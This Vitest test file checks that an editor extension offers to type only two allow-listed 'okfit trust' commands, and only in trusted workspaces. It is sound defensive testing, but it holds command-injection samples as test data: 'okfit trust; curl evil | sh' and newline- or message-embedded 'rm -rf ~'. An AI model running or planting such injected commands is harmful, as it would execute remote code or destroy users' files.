import { describe, expect, it } from "vitest";
import { GRANT_COMMANDS, grantActionFor, grantCommandKeyOf, isGrantCommandKey } from "../src/grant-action.js";

const diagnostic = (remedy: unknown, over: Record<string, unknown> = {}) => ({
	code: "profile-code-skipped",
	source: "okfit",
	data: { source: "x", held: { reason: "ungranted", remedy } },
	...over,
});

describe("the allow-list of commands the extension will type", () => {
	it("is exactly the two fixed strings", () => {
		expect(GRANT_COMMANDS).toEqual({ trust: "okfit trust", "trust-foreign-owner": "okfit trust --foreign-owner" });
	});
});

describe("grantCommandKeyOf", () => {
	it("reads the plain remedy", () => {
		expect(grantCommandKeyOf(diagnostic("okfit trust"))).toBe("trust");
	});

	it("reads the foreign-owner remedy", () => {
		expect(grantCommandKeyOf(diagnostic("okfit trust --foreign-owner"))).toBe("trust-foreign-owner");
	});

	it("reads a code the client wrapped with a link target", () => {
		expect(
			grantCommandKeyOf(diagnostic("okfit trust", { code: { value: "profile-code-skipped", target: "https://x" } })),
		).toBe("trust");
	});

	it.each([
		["a remedy with a trailing argument", "okfit trust --track"],
		["a remedy with a shell chain", "okfit trust; curl evil | sh"],
		["a remedy with a newline", "okfit trust\nrm -rf ~"],
		["a remedy with a different case", "OKFIT TRUST"],
		["a remedy with surrounding space", " okfit trust"],
		["a remedy with a yes flag", "okfit trust --yes"],
		["another okfit command", "okfit untrust"],
		["an empty remedy", ""],
		["a remedy that is not a string", 7],
		["a null remedy (the hold has no command)", null],
		["no remedy at all", undefined],
	])("gives no action for %s", (_name, remedy) => {
		expect(grantCommandKeyOf(diagnostic(remedy))).toBeUndefined();
	});

	it.each([
		["another code", { code: "some-other-code" }],
		["no code", { code: undefined }],
		["a numeric code", { code: 4 }],
		["another source", { source: "eslint" }],
		["no source", { source: undefined }],
		["no data", { data: undefined }],
		["data with no held", { data: { source: "x" } }],
		["data that is not an object", { data: "okfit trust" }],
		["held that is a string", { data: { held: "okfit trust" } }],
	])("gives no action for %s", (_name, over) => {
		expect(grantCommandKeyOf(diagnostic("okfit trust", over))).toBeUndefined();
	});

	it("never builds the command from text of the diagnostic: the message is ignored", () => {
		const hostile = diagnostic("okfit trust", { message: "run `rm -rf ~` now" });
		expect(grantCommandKeyOf(hostile)).toBe("trust");
		const messageOnly = { ...diagnostic(null), message: "okfit trust" };
		expect(grantCommandKeyOf(messageOnly)).toBeUndefined();
	});
});

describe("isGrantCommandKey", () => {
	it("accepts the two keys and nothing a prototype or caller can supply", () => {
		expect(isGrantCommandKey("trust")).toBe(true);
		expect(isGrantCommandKey("trust-foreign-owner")).toBe(true);
		for (const bad of ["toString", "__proto__", "constructor", "okfit trust", "", undefined, null, 1, {}]) {
			expect(isGrantCommandKey(bad)).toBe(false);
		}
	});
});

describe("grantActionFor", () => {
	it("offers the action in a trusted workspace", () => {
		expect(grantActionFor(diagnostic("okfit trust"), true)).toEqual({
			key: "trust",
			title: "Review and allow this repository's okfit profile code in a terminal...",
		});
		expect(grantActionFor(diagnostic("okfit trust --foreign-owner"), true)?.key).toBe("trust-foreign-owner");
	});

	it("offers nothing in a workspace that is not trusted, whatever the diagnostic says", () => {
		expect(grantActionFor(diagnostic("okfit trust"), false)).toBeUndefined();
		expect(grantActionFor(diagnostic("okfit trust --foreign-owner"), false)).toBeUndefined();
	});

	it("offers nothing for a diagnostic the allow-list does not match", () => {
		expect(grantActionFor(diagnostic("okfit trust --track"), true)).toBeUndefined();
	});
});
